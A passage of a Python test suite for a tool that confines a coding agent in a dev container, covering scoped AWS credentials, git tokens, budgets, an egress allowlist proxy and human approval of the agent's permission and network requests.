        return session, layout

    def test_no_credentials_are_issued(self, started):
        session, _layout = started
        assert session._states == []
        assert session._rotator is None
        assert not (session.aws_dir / "config").exists()
        assert session.metadata.access_key_ids == []

    def test_aws_is_not_mounted_and_perm_is_not_wired(self, started, workspace):
        session, layout = started
        config = json.loads(session._devcontainer_file().read_text())
        assert not any(f"target={AWS_MOUNT}" in m for m in config["mounts"])
        assert not any(PERM_COMMAND in m for m in config["mounts"])
        assert not (layout.context_dir(session.session_id) / CONTEXT_FILE).exists()

    def test_the_container_is_still_confined(self, started, workspace):
        session, _layout = started
        config = json.loads(session._devcontainer_file().read_text())
        assert "--cap-drop=ALL" in config["runArgs"]
        assert "--security-opt=no-new-privileges:true" in config["runArgs"]
        assert f"--network={network_name(session.ws_hash)}" in config["runArgs"]
        # Over SSH, the default, the workspace has no .devcontainer to mount: its devcontainer.json is on the host.
        assert not any(".devcontainer" in m for m in config["mounts"])
        assert not (workspace / ".devcontainer").exists()

    def test_the_session_is_active_and_recorded_at_stop(self, started):
        session, layout = started
        assert json.loads(layout.active_file(session.ws_hash).read_text())["session_id"] == session.session_id
        session.stop()
        assert not layout.active_file(session.ws_hash).exists()
        meta = load_metadata(session.session_dir)
        assert meta is not None and meta.profiles == [] and meta.end_time

    def test_the_automatic_scan_runs_at_once(self, started, quiet_host):
        """No CloudTrail to wait for: the chat, the requests and the refusals are reviewed as the session ends."""
        session, _layout = started
        session.config.analysis.auto_minutes = 5
        session.stop()
        [cmd] = quiet_host.auto_report_cmds
        assert cmd[cmd.index("--after") + 1] == "0"

    def test_git_reads_the_session_config_and_its_tokens_go_at_stop(self, quiet_host, workspace, tmp_path, monkeypatch):
        from cactus.config import GitConfig, GitCredential

        monkeypatch.setattr(session_module.boto3, "Session", _no_aws_calls)
        token = tmp_path / "token"
        token.write_text("ghp_x\n")
        token.chmod(0o600)
        config = Config(profiles=[], git=GitConfig(credentials=[GitCredential("github.com", token, remotes=["acme/*"])]))
        session = make_session(config, workspace, Layout(tmp_path / ".cactus"))
        session.start()
        devcontainer = json.loads(session._devcontainer_file().read_text())
        git_dir = session.layout.git_dir(session.session_id)
        assert devcontainer["containerEnv"]["GIT_CONFIG_GLOBAL"] == "/run/cactus/git/gitconfig"
        assert devcontainer["containerEnv"]["GIT_CONFIG_NOSYSTEM"] == "1"
        assert any(m.endswith("target=/run/cactus/git,type=bind,readonly") for m in devcontainer["mounts"])
        assert (git_dir / "credentials").exists() and session.metadata.git["remotes"] == {"github.com": ["acme/*"]}
        session.stop()
        assert not (git_dir / "credentials").exists()
        assert "ghp_x" not in (session.session_dir / "meta.json").read_text()

    def test_a_broken_git_token_stops_the_start(self, quiet_host, workspace, tmp_path, monkeypatch):
        from cactus.config import GitConfig, GitCredential

        monkeypatch.setattr(session_module.boto3, "Session", _no_aws_calls)
        config = Config(profiles=[], git=GitConfig(credentials=[GitCredential("github.com", tmp_path / "nope")]))
        session = make_session(config, workspace, Layout(tmp_path / ".cactus"))
        with pytest.raises(SessionError, match="git token file"):
            session.start()
        assert not (workspace / ".devcontainer").exists()


class TestMonitorWiring:
    def test_monitor_minutes_starts_and_stops_the_monitor(self, quiet_host, workspace, tmp_path, monkeypatch):
        from cactus.config import AnalysisConfig
        from cactus.monitor import Monitor

        started = []
        monkeypatch.setattr(Monitor, "start", lambda self: started.append(self))
        monkeypatch.setattr(session_module.boto3, "Session", _no_aws_calls)
        session = make_session(Config(profiles=[], analysis=AnalysisConfig(monitor_minutes=15)), workspace,
                               Layout(tmp_path / ".cactus"))
        session.start()
        assert started == [session.monitor] and session.monitor.interval == 900
        session.stop()
        assert session.monitor._stop.is_set()


    def test_a_budget_is_counted_while_the_session_runs(self, quiet_host, workspace, tmp_path, monkeypatch, capsys):
        from cactus.budget import BUDGET_FILE, BudgetWatch
        from cactus.config import BudgetConfig

        started = []
        monkeypatch.setattr(BudgetWatch, "start", lambda self: started.append(self))
        monkeypatch.setattr(session_module.boto3, "Session", _no_aws_calls)
        session = make_session(Config(profiles=[], budget=BudgetConfig(agent_tokens=5000, aws_usd=3)), workspace,
                               Layout(tmp_path / ".cactus"))
        session.start()
        out = capsys.readouterr().out
        assert started == [session.budget] and "Budget: 5,000 agent tokens" in out
        assert "budget.aws_usd does not apply" in out  # no AWS in this session
        session.stop()
        assert session.budget._stop.is_set() and (session.session_dir / BUDGET_FILE).exists()

    def test_a_session_without_aws_tells_the_agent_its_budget(self, quiet_host, workspace, tmp_path, monkeypatch):
        """No AWS rules to give, but the token budget applies: the managed instructions say it, and only it."""
        from cactus.budget import BudgetWatch
        from cactus.config import BudgetConfig

        monkeypatch.setattr(BudgetWatch, "start", lambda self: None)
        monkeypatch.setattr(session_module.boto3, "Session", _no_aws_calls)
        session = make_session(Config(profiles=[], budget=BudgetConfig(agent_tokens=5000, aws_usd=3)), workspace,
                               Layout(tmp_path / ".cactus"))
        session.start()
        try:
            text = (session.layout.context_dir(session.session_id) / CONTEXT_FILE).read_text()
            assert "## Budget" in text and "**5k**" in text and "no AWS credentials" in text
            assert "AWS spend" not in text and "AWS resources" not in text  # nothing that needs AWS
            assert "## AWS access" not in text and PERM_COMMAND not in text
            devcontainer = json.loads(session._devcontainer_file().read_text())
            assert any(f"/sessions/{session.session_id}/context,target=/etc/claude-code,type=bind,readonly" in m
                       for m in devcontainer["mounts"])
        finally:
            session.stop()

    def test_an_aws_budget_is_said_to_be_approximate(self, workspace, tmp_path, monkeypatch, capsys):
        from cactus.budget import BudgetWatch
        from cactus.config import AnalysisConfig, BudgetConfig

        monkeypatch.setattr(BudgetWatch, "start", lambda self: None)
        session = make_session(Config(profiles=["default"], budget=BudgetConfig(aws_usd=5),
                                      analysis=AnalysisConfig(monitor_minutes=10)), workspace,
                               Layout(tmp_path / ".cactus"))
        session._start_budget()
        out = capsys.readouterr().out
        assert session.budget.aws_checked and "$5.00 of AWS spend" in out
        assert "approximate estimate" in out and "data events" in out and "AWS Budgets" in out

    def test_no_budget_no_thread(self, quiet_host, workspace, tmp_path, monkeypatch):
        monkeypatch.setattr(session_module.boto3, "Session", _no_aws_calls)
        session = make_session(Config(profiles=[]), workspace, Layout(tmp_path / ".cactus"))
        session.start()
        try:
            assert session.budget is None
        finally:
            session.stop()

class TestEgressAllowlist:
    """`egress: allowlist`: an internal network, the proxy as its only way out, fail closed."""

    def start(self, quiet_host, workspace, tmp_path, monkeypatch, **egress):
        from cactus.config import EgressConfig

        monkeypatch.setattr(session_module.boto3, "Session", _no_aws_calls)
        config = Config(profiles=[], egress=EgressConfig(mode="allowlist", **egress))
        session = make_session(config, workspace, Layout(tmp_path / ".cactus"))
        session.start()
        return session

    def test_the_container_gets_an_internal_network_and_the_proxy(self, quiet_host, workspace, tmp_path, monkeypatch):
        session = self.start(quiet_host, workspace, tmp_path, monkeypatch, allow=["registry.corp.example"])
        network = network_name(session.ws_hash)
        assert network in quiet_host.internal and f"cactus-egress-{session.ws_hash}" in quiet_host.started
        devcontainer = json.loads(session._devcontainer_file().read_text())
        assert f"--network={network}" in devcontainer["runArgs"]
        assert devcontainer["containerEnv"]["HTTPS_PROXY"] == f"http://cactus-egress-{session.ws_hash}:3128"
        assert "registry.corp.example" in session.metadata.egress["allow"]
        session.stop()
        assert ["rm", "-f", f"cactus-egress-{session.ws_hash}"] in quiet_host.calls

    def test_no_internal_network_means_no_session(self, quiet_host, workspace, tmp_path, monkeypatch):
        from cactus.config import EgressConfig

        monkeypatch.setattr(session_module.boto3, "Session", _no_aws_calls)
        quiet_host.available = False  # Docker unreachable
        session = make_session(Config(profiles=[], egress=EgressConfig(mode="allowlist")), workspace,
                               Layout(tmp_path / ".cactus"))
        with pytest.raises(SessionError, match="internal network"):
            session.start()
        assert not (workspace / ".devcontainer").exists()

    def test_an_open_session_keeps_an_open_network(self, quiet_host, workspace, tmp_path, monkeypatch):
        monkeypatch.setattr(session_module.boto3, "Session", _no_aws_calls)
        session = make_session(Config(profiles=[]), workspace, Layout(tmp_path / ".cactus"))
        session.start()
        assert network_name(session.ws_hash) not in quiet_host.internal and quiet_host.started == []
        assert "HTTPS_PROXY" not in json.loads(session._devcontainer_file().read_text())["containerEnv"]


def _no_aws_calls(*args, **kwargs):
    raise AssertionError("a session started with no AWS access must not create a boto3 session")


class TestClaudePerm:
    """One switch: the managed CLAUDE.md and the `cactus-perm` channel, both on by default."""

    def test_default_session_has_the_instructions_and_the_channel(self, monkeypatch, quiet_host, layout, workspace, capsys):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        try:
            text = (layout.context_dir(session.session_id) / CONTEXT_FILE).read_text()
            assert session.session_id in text
            assert "| `default` | 123456789012 | CactusAgentRole | ReadOnlyAccess |" in text
            assert "AccessDenied" in text and "do not work around it" in text
            assert f"`{PERM_COMMAND} request request.json`" in text  # the instructions say how to ask
            devcontainer = json.loads(session._devcontainer_file().read_text())
            assert any(f"/sessions/{session.session_id}/context,target=/etc/claude-code,type=bind,readonly" in m for m in devcontainer["mounts"])
            assert any(f"/sessions/{session.session_id}/bin/{PERM_COMMAND}," in m for m in devcontainer["mounts"])
            assert session._channel is not None
            assert f"{PERM_COMMAND}: enabled" in capsys.readouterr().out
        finally:
            session.stop()

    def test_switched_off_has_neither(self, monkeypatch, quiet_host, layout, workspace, capsys):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(ask_access=False), workspace, layout)
        session.start()
        try:
            # No instructions, no request channel; the managed directory stays,
            # with the journal's hooks alone.
            context = layout.context_dir(session.session_id)
            assert sorted(p.name for p in context.iterdir()) == ["managed-settings.json"]
            assert set(json.loads((context / "managed-settings.json").read_text())) == {"hooks"}
            assert not layout.requests_dir(session.session_id).exists()
            assert session._channel is None
            devcontainer = json.loads(session._devcontainer_file().read_text())
            assert not any(PERM_COMMAND in m for m in devcontainer["mounts"])
            assert f"{PERM_COMMAND}: disabled" in capsys.readouterr().out
        finally:
            session.stop()


class TestSharedLogin:
    """The Claude login is copied between claude-auth/ and the workspace's claude-data, newest wins."""

    def test_shared_login_reaches_a_new_workspace_before_the_container(self, monkeypatch, quiet_host, layout, workspace):
        layout.ensure()
        shared = layout.claude_auth / CREDENTIALS_FILE
        shared.write_text('{"claudeAiOauth": {"accessToken": "shared"}}')
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        try:
            local = layout.claude_data_dir(session.ws_hash) / CREDENTIALS_FILE
            assert local.read_text() == shared.read_text()
            assert not local.is_symlink()
            assert os.stat(local).st_mode & 0o777 == 0o600
        finally:
            session.stop()

    def test_login_made_inside_the_container_is_shared_at_stop(self, monkeypatch, quiet_host, layout, workspace, capsys):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        assert "Claude Code login: none yet" in capsys.readouterr().out
        # Claude Code signs in (or refreshes): a new file in the workspace's ~/.claude.
        local = layout.claude_data_dir(session.ws_hash) / CREDENTIALS_FILE
        local.write_text('{"claudeAiOauth": {"refreshToken": "fresh"}}')
        session.stop()
        assert (layout.claude_auth / CREDENTIALS_FILE).read_text() == local.read_text()

    def test_stop_after_a_crash_still_shares_the_login(self, quiet_host, layout, workspace):
        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash, "cactus-00000000000000cc")
        layout.active_file(ws_hash).write_text('{"session_id": "cactus-00000000000000cc", "pid": 999999999}')
        save_metadata(SessionMetadata("cactus-00000000000000cc", "t", agents=["claude-code"]),
                      layout.session_dir("cactus-00000000000000cc"))
        local = layout.claude_data_dir(ws_hash) / CREDENTIALS_FILE
        local.write_text('{"claudeAiOauth": {"refreshToken": "after-crash"}}')
        assert stop_workspace(str(workspace), layout) is True  # the crashed session's leftovers cleaned up
        assert (layout.claude_auth / CREDENTIALS_FILE).read_text() == local.read_text()


class TestPermissionRequests:
    """`cactus-perm` on one side, Y/N/A on the other."""

    def start(self, monkeypatch, layout, workspace, assume_role_responses=2, config=None):
        sts, stubber = stubbed_sts(assume_role_responses=assume_role_responses)
        use_sts(monkeypatch, sts)
        session = make_session(config or perm_config(), workspace, layout)
        session.start()
        return session, stubber

    def test_channel_is_prepared_before_the_container_starts(self, monkeypatch, quiet_host, layout, workspace, capsys):
        session, _ = self.start(monkeypatch, layout, workspace, assume_role_responses=1)
        try:
            sid = session.session_id
            assert layout.requests_dir(sid).is_dir() and layout.responses_dir(sid).is_dir()
            command = layout.bin_dir(sid) / PERM_COMMAND
            assert command.read_text().startswith("#!/bin/bash")
            assert os.stat(command).st_mode & 0o100
            text = (layout.context_dir(sid) / CONTEXT_FILE).read_text()  # implied by permission requests
            assert f"`{PERM_COMMAND} request request.json`" in text and "smallest scope" in text
            devcontainer = json.loads(session._devcontainer_file().read_text())
            assert any(f"/sessions/{sid}/bin/{PERM_COMMAND},target=/usr/local/bin/{PERM_COMMAND},type=bind,readonly" in m for m in devcontainer["mounts"])
            assert f"{PERM_COMMAND}: enabled" in capsys.readouterr().out
            assert session.handle_requests() == 0
        finally:
            session.stop()

    def test_approve_for_this_session(self, monkeypatch, quiet_host, layout, workspace, capsys):
        session, stubber = self.start(monkeypatch, layout, workspace)
        try:
            drop_request(session, "100", {**REQUEST, "profile": "default"})
            assert session.handle_requests(prompt_input=lambda _: "y") == 1

            out = capsys.readouterr().out
            assert "PERMISSION REQUEST 100  (profile default, account 123456789012)" in out
            assert '"s3:PutObject"' in out and "aws s3 cp report.json" in out
            assert "approved (this session)" in out

            assert read_response(session, "100")["status"] == "approved"
            assert not (layout.requests_dir(session.session_id) / "req-100.json").exists()
            # New credentials with the widened inline policy, recorded like any rotation.
            creds = json.loads((session.aws_dir / "default.json").read_text())
            assert creds["AccessKeyId"] == "ASIAEXAMPLE000001"
            inline = json.loads(session._states[0].params.inline_policy)["Statement"]
            assert [s["Sid"] for s in inline] == ["Grant100", ASSUME_ROLE_DENY_SID]
            assert inline[0]["Action"] == ["s3:PutObject"]
            meta = load_metadata(session.session_dir)
            assert meta.access_key_ids == ["ASIAEXAMPLE000000", "ASIAEXAMPLE000001"]
            assert meta.session_policies["default"]["grants"] == ["Grant100"]
            assert "Grant100" in (layout.context_dir(session.session_id) / CONTEXT_FILE).read_text() or "1 granted statement(s)" in (layout.context_dir(session.session_id) / CONTEXT_FILE).read_text()
            # Not persisted: `y` is for this session only.
            assert not layout.workspace_policy_file(session.ws_hash, "default").exists()
            log = [json.loads(line) for line in layout.permission_log(session.session_id).read_text().splitlines()]
            assert log[0]["status"] == "approved" and log[0]["answer"] == "session" and log[0]["request"]["id"] == "100"
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    def test_always_persists_for_the_workspace(self, monkeypatch, quiet_host, layout, workspace, capsys):
        session, _ = self.start(monkeypatch, layout, workspace)
        drop_request(session, "200", REQUEST)  # single profile: `profile` may be omitted
        session.handle_requests(prompt_input=lambda _: "A")
        session.stop()
        assert read_response(session, "200")["status"] == "approved"
        assert "every future session on this workspace" in read_response(session, "200")["message"]

        persisted = json.loads(layout.workspace_policy_file(session.ws_hash, "default").read_text())
        assert [s["Sid"] for s in persisted["Statement"]] == ["Grant200"]
        assert os.stat(layout.workspace_policy_file(session.ws_hash, "default")).st_mode & 0o777 == 0o600

        # The next session on this workspace starts with the grant in its inline policy, and says so.
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        again = make_session(Config(), workspace, layout)
        again.start()
        try:
            inline = json.loads(again._states[0].params.inline_policy)["Statement"]
            assert [s["Sid"] for s in inline] == ["Grant200", ASSUME_ROLE_DENY_SID]
            assert "1 granted statement(s)" in capsys.readouterr().out
            assert load_metadata(again.session_dir).session_policies["default"]["grants"] == ["Grant200"]
        finally:
            again.stop()

        # Another workspace is not affected.
        other = workspace.parent / "other"
        other.mkdir()
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        elsewhere = make_session(Config(), other, layout)
        elsewhere.start()
        try:
            assert [s["Sid"] for s in json.loads(elsewhere._states[0].params.inline_policy)["Statement"]] == [ASSUME_ROLE_DENY_SID]
        finally:
            elsewhere.stop()

    def test_deny(self, monkeypatch, quiet_host, layout, workspace):
        session, stubber = self.start(monkeypatch, layout, workspace, assume_role_responses=1)
        try:
            drop_request(session, "300", REQUEST)
            session.handle_requests(prompt_input=lambda _: "n")
            response = read_response(session, "300")
            assert response["status"] == "denied" and "Do not repeat" in response["message"]
            assert ASSUME_ROLE_DENY_SID in session._states[0].params.inline_policy and "Grant300" not in session._states[0].params.inline_policy
            assert json.loads((session.aws_dir / "default.json").read_text())["AccessKeyId"] == "ASIAEXAMPLE000000"
            stubber.assert_no_pending_responses()  # no second AssumeRole
        finally:
            session.stop()

    def test_edit_then_approve_grants_the_edited_statements(self, monkeypatch, quiet_host, layout, workspace, capsys):
        session, stubber = self.start(monkeypatch, layout, workspace)
        try:
            drop_request(session, "800", {**REQUEST, "profile": "default"})
            narrower = [{"Effect": "Allow", "Action": "s3:PutObject", "Resource": "arn:aws:s3:::bucket/reports/report.json"}]
            editor = editor_writing(json.dumps(narrower))
            assert session.handle_requests(prompt_input=answers("e", "y"), open_editor=editor) == 1

            out = capsys.readouterr().out
            assert out.count("PERMISSION REQUEST 800") == 2  # shown again, edited, before the decision
            assert "Your changes:" in out and '-      "arn:aws:s3:::bucket/reports/*"' in out
            assert "approved (this session, changed by the user)" in out

            # The policy holds what the user wrote, not what the agent asked.
            inline = json.loads(session._states[0].params.inline_policy)["Statement"]
            assert [s["Sid"] for s in inline] == ["Grant800", ASSUME_ROLE_DENY_SID]
            assert inline[0]["Resource"] == ["arn:aws:s3:::bucket/reports/report.json"]
            assert json.loads((session.aws_dir / "default.json").read_text())["AccessKeyId"] == "ASIAEXAMPLE000001"

            # The agent is told, with the granted statements and the diff.
            response = read_response(session, "800")
            assert response["status"] == "approved" and response["edited"] is True
            assert response["statements"] == inline[:1]
            assert "WITH CHANGES" in response["message"] and "requested -> granted" in response["message"]
            assert response["diff"].startswith("--- requested\n+++ edited-by-user\n")
            assert '+      "arn:aws:s3:::bucket/reports/report.json"' in response["diff"]
            assert response["diff"] in response["message"]

            # The log keeps both: the agent's request and what the user granted.
            [entry] = [json.loads(line) for line in layout.permission_log(session.session_id).read_text().splitlines()]
            assert entry["status"] == "approved" and entry["answer"] == "session" and entry["edited"] is True
            assert entry["request"]["statements"][0]["Resource"] == ["arn:aws:s3:::bucket/reports/*"]
            assert entry["edited_statements"] == inline[:1] and entry["diff"] == response["diff"]
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    def test_edit_then_always_persists_the_edited_statements(self, monkeypatch, quiet_host, layout, workspace):
        session, _ = self.start(monkeypatch, layout, workspace)
        try:
            drop_request(session, "801", REQUEST)
            editor = editor_writing(json.dumps([{"Effect": "Allow", "Action": "s3:GetObject", "Resource": "arn:aws:s3:::bucket/reports/*"}]))
            session.handle_requests(prompt_input=answers("e", "a"), open_editor=editor)
            persisted = json.loads(layout.workspace_policy_file(session.ws_hash, "default").read_text())
            assert persisted["Statement"] == [{"Sid": "Grant801", "Effect": "Allow", "Action": ["s3:GetObject"], "Resource": ["arn:aws:s3:::bucket/reports/*"]}]
            assert "every future session" in read_response(session, "801")["message"]
        finally:
            session.stop()

    def test_rejected_edits_change_nothing_and_ask_again(self, monkeypatch, quiet_host, layout, workspace, capsys):
        session, stubber = self.start(monkeypatch, layout, workspace)
        try:
            drop_request(session, "802", REQUEST)
            too_big = json.dumps([{"Effect": "Allow", "Action": [f"svc:Action{i:04d}" for i in range(200)], "Resource": "*"}])
            edits = iter([editor_writing("{oops"), editor_writing(too_big), editor_writing(""), editor_writing(json.dumps(REQUEST["statements"]))])
            session.handle_requests(prompt_input=answers("e", "e", "e", "e", "y"), open_editor=lambda path: next(edits)(path))

            out = capsys.readouterr().out
            assert "Edit not applied (not valid JSON" in out
            assert "Edit not applied (inline session policy is" in out
            assert out.count("No change.") == 2
            assert out.count("PERMISSION REQUEST 802") == 5
            response = read_response(session, "802")
            assert response["status"] == "approved" and response["edited"] is False and "statements" not in response
            assert "WITH CHANGES" not in response["message"]
            assert json.loads(session._states[0].params.inline_policy)["Statement"][0]["Resource"] == ["arn:aws:s3:::bucket/reports/*"]
            [entry] = [json.loads(line) for line in layout.permission_log(session.session_id).read_text().splitlines()]
            assert "edited" not in entry
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    def test_edit_then_deny_is_logged_with_the_edit(self, monkeypatch, quiet_host, layout, workspace):
        session, stubber = self.start(monkeypatch, layout, workspace, assume_role_responses=1)
        try:
            drop_request(session, "803", REQUEST)
            editor = editor_writing(json.dumps([{"Effect": "Allow", "Action": "s3:GetObject", "Resource": "*"}]))
            session.handle_requests(prompt_input=answers("e", "n"), open_editor=editor)
            response = read_response(session, "803")
            assert response["status"] == "denied" and "edited" not in response
            [entry] = [json.loads(line) for line in layout.permission_log(session.session_id).read_text().splitlines()]
            assert entry["status"] == "denied" and entry["edited"] is True
            assert entry["edited_statements"][0]["Action"] == ["s3:GetObject"]
            assert entry["warnings"] == [] and entry["edited_warnings"] == ["statement 1: Resource * without a condition"]
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    def test_editor_failure_keeps_the_statements(self, monkeypatch, quiet_host, layout, workspace, capsys):
        session, _ = self.start(monkeypatch, layout, workspace, assume_role_responses=1)
        try:
            drop_request(session, "804", REQUEST)

            def no_editor(_path):
                raise EditorError("no editor found: set $EDITOR (or install nano or vi)")

            session.handle_requests(prompt_input=answers("e", "n"), open_editor=no_editor)
            assert "Edit not applied (no editor found" in capsys.readouterr().out
            assert read_response(session, "804")["status"] == "denied"
        finally:
            session.stop()

    def test_no_terminal_is_a_deny(self, monkeypatch, quiet_host, layout, workspace):
        session, _ = self.start(monkeypatch, layout, workspace, assume_role_responses=1)
        try:
            drop_request(session, "301", REQUEST)

            def eof(_prompt):
                raise EOFError

            session.handle_requests(prompt_input=eof)
            assert "no terminal" in read_response(session, "301")["message"]
        finally:
            session.stop()

    def test_malformed_requests_are_rejected_without_asking(self, monkeypatch, quiet_host, layout, workspace):
        session, stubber = self.start(monkeypatch, layout, workspace, assume_role_responses=1)
        try:
            (layout.requests_dir(session.session_id) / "req-400.json").write_text("{oops")
            drop_request(session, "401", {**REQUEST, "profile": "prod"})
            drop_request(session, "402", {**REQUEST, "statements": [{"Effect": "Allow", "Resource": "*"}]})

            def never(_prompt):
                raise AssertionError("the user must not be asked")

            assert session.handle_requests(prompt_input=never) == 3
            assert "not valid JSON" in read_response(session, "400")["message"]
            assert "'profile' must be one of the session profiles: default" in read_response(session, "401")["message"]
            assert "exactly one of Action or NotAction" in read_response(session, "402")["message"]
            assert all("send it again" in read_response(session, i)["message"] for i in ("400", "401", "402"))
            log = [json.loads(line) for line in layout.permission_log(session.session_id).read_text().splitlines()]
            assert [e["status"] for e in log] == ["rejected"] * 3
            assert log[2]["raw"].startswith("{")
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    def test_too_large_a_policy_is_rejected_before_asking(self, monkeypatch, quiet_host, layout, workspace):
        session, _ = self.start(monkeypatch, layout, workspace, assume_role_responses=1)
        try:
            big = {**REQUEST, "statements": [
                {"Effect": "Allow", "Action": [f"svc:Action{i:04d}" for i in range(200)], "Resource": "*"}]}
            drop_request(session, "500", big)
            session.handle_requests(prompt_input=lambda _: "y")
            assert "AssumeRole allows 2048" in read_response(session, "500")["message"]
        finally:
            session.stop()

    def test_assume_role_failure_keeps_the_previous_policy(self, monkeypatch, quiet_host, layout, workspace):
        sts, stubber = stubbed_sts()
        stubber.add_client_error("assume_role", "MalformedPolicyDocument", "Syntax errors in policy.")
        use_sts(monkeypatch, sts)
        session = make_session(perm_config(), workspace, layout)
        session.start()
        try:
            drop_request(session, "600", REQUEST)
            session.handle_requests(prompt_input=lambda _: "a")
            response = read_response(session, "600")
            assert response["status"] == "rejected" and "MalformedPolicyDocument" in response["message"]
            assert "Grant600" not in session._states[0].params.inline_policy
            assert session._states[0].policy.grants == []
            assert not layout.workspace_policy_file(session.ws_hash, "default").exists()
            assert json.loads((session.aws_dir / "default.json").read_text())["AccessKeyId"] == "ASIAEXAMPLE000000"
        finally:
            session.stop()

    def test_multi_profile_request_targets_one_profile(self, monkeypatch, quiet_host, layout, workspace):
        stubs = {"dev-a": stubbed_sts(account="1" * 12, assume_role_responses=2), "prod-x": stubbed_sts(account="2" * 12)}
        use_aws(monkeypatch, lambda p: {"sts": stubs[p][0]})
        session = make_session(perm_config(profiles=["dev-a", "prod-x"]), workspace, layout)
        session.start()
        try:
            drop_request(session, "700", {**REQUEST, "profile": "dev-a"})
            session.handle_requests(prompt_input=lambda _: "y")
            assert read_response(session, "700")["status"] == "approved"
            assert "Grant700" in session._states[0].params.inline_policy
            assert "Grant700" not in session._states[1].params.inline_policy
            assert json.loads((session.aws_dir / "dev-a.json").read_text())["AccessKeyId"] == "ASIAEXAMPLE000001"
            assert json.loads((session.aws_dir / "prod-x.json").read_text())["AccessKeyId"] == "ASIAEXAMPLE000000"
            for _, stubber in stubs.values():
                stubber.assert_no_pending_responses()
        finally:
            session.stop()

    def test_bad_workspace_grants_file_fails_before_any_aws_call(self, monkeypatch, quiet_host, layout, workspace):
        ws_hash = workspace_hash(str(workspace))
        path = layout.workspace_policy_file(ws_hash, "default")
        path.parent.mkdir(parents=True)
        path.write_text("{not json")
        sts = boto3.client("sts", region_name="us-east-1")
        Stubber(sts).activate()
        use_sts(monkeypatch, sts)
        with pytest.raises(SessionError, match="not valid JSON"):
            make_session(Config(), workspace, layout).start()


class FakeIam:
    """The host's IAM, for revocation: records the role policy it is given."""

    def __init__(self, fail=None):
        self.document = None
        self.fail = fail
        self.calls = []

    def get_role_policy(self, RoleName, PolicyName):
        from botocore.exceptions import ClientError

        if self.document is None:
            raise ClientError({"Error": {"Code": "NoSuchEntity", "Message": "none"}}, "GetRolePolicy")
        return {"PolicyDocument": json.loads(self.document)}

    def put_role_policy(self, RoleName, PolicyName, PolicyDocument):
        from botocore.exceptions import ClientError

        if self.fail:
            raise ClientError({"Error": {"Code": "AccessDenied", "Message": self.fail}}, "PutRolePolicy")
        self.calls.append((RoleName, PolicyName))
        self.document = PolicyDocument

    def delete_role_policy(self, RoleName, PolicyName):
        self.calls.append(("delete", RoleName, PolicyName))
        self.document = None


NETWORK = {"type": "network", "reason": "Task: install the dependencies", "hosts": ["registry.example.com"],
           "expected_calls": ["npm install"]}


class TestNetworkRequests:
    """`cactus-perm` asking for a host the egress allowlist refuses."""

    def start(self, monkeypatch, layout, workspace, egress="allowlist"):
        from cactus.config import EgressConfig

        sts, _ = stubbed_sts(assume_role_responses=1)
        use_sts(monkeypatch, sts)
        session = make_session(perm_config(egress=EgressConfig(mode=egress)), workspace, layout)
        session.start()
        return session

    def proxy_allow(self, session):
        return json.loads(session.egress.config_file.read_text())["allow"]

    def test_approved_hosts_reach_the_proxy_at_once(self, monkeypatch, quiet_host, layout, workspace, capsys):
        session = self.start(monkeypatch, layout, workspace)
        try:
            assert "registry.example.com" not in self.proxy_allow(session)
            context = (layout.context_dir(session.session_id) / CONTEXT_FILE).read_text()
            assert '{"type": "network",' in context  # the agent is told how to ask
            drop_request(session, "300", NETWORK)
            assert session.handle_requests(prompt_input=lambda _: "y") == 1
            out = capsys.readouterr().out
            assert "NETWORK REQUEST 300" in out and "registry.example.com" in out
            answer = read_response(session, "300")
            assert answer["status"] == "approved" and answer["hosts"] == ["registry.example.com"]
            # The file the proxy reads again at its next connection, and the agent's instructions.
            assert "registry.example.com" in self.proxy_allow(session)
            assert "`registry.example.com`" in (layout.context_dir(session.session_id) / CONTEXT_FILE).read_text()
            assert load_metadata(session.session_dir).egress["approved"] == ["registry.example.com"]
            [entry] = read_log(layout.permission_log(session.session_id))
            assert entry["status"] == "approved" and entry["request"]["hosts"] == ["registry.example.com"]
            # `y` is this session only.
            assert not layout.workspace_egress_file(session.ws_hash).exists()
        finally:
            session.stop()

    def test_always_keeps_the_hosts_for_the_workspace(self, monkeypatch, quiet_host, layout, workspace, capsys):
        session = self.start(monkeypatch, layout, workspace)
        drop_request(session, "301", NETWORK)
        session.handle_requests(prompt_input=lambda _: "a")
        session.stop()
        assert "every future session on this workspace" in read_response(session, "301")["message"]
        assert os.stat(layout.workspace_egress_file(session.ws_hash)).st_mode & 0o777 == 0o600
        again = self.start(monkeypatch, layout, workspace)
        try:
            assert "registry.example.com" in self.proxy_allow(again)
            assert "approved for this workspace earlier: registry.example.com" in capsys.readouterr().out
        finally:
            again.stop()

    def test_denied_changes_nothing(self, monkeypatch, quiet_host, layout, workspace):
        session = self.start(monkeypatch, layout, workspace)
        try:
            drop_request(session, "302", NETWORK)
            session.handle_requests(prompt_input=lambda _: "n")
            assert read_response(session, "302")["status"] == "denied"
            assert "registry.example.com" not in self.proxy_allow(session)
        finally:
            session.stop()

    @pytest.mark.parametrize("hosts, egress, reason", [
        (["x.elb.amazonaws.com"], "allowlist", "deny list"),
        (["sts.amazonaws.com"], "allowlist", "already on the allowlist"),
        (["https://example.com/x"], "allowlist", "not a host name"),
        (["registry.example.com"], "open", "not an allowlist"),
    ])
    def test_what_cannot_be_applied_is_returned_without_asking(self, monkeypatch, quiet_host, layout, workspace,
                                                               hosts, egress, reason):
        session = self.start(monkeypatch, layout, workspace, egress=egress)
        try:
            drop_request(session, "303", {**NETWORK, "hosts": hosts})
            session.handle_requests(prompt_input=lambda _: pytest.fail("a rejected request is never asked about"))
            answer = read_response(session, "303")
            assert answer["status"] == "rejected" and reason in answer["message"]
        finally:
            session.stop()


REAL_POPEN = subprocess_module.Popen


class TestGitClone:
    """git.clone: the container gets a copy of the repository; a branch comes back only when the user says so."""

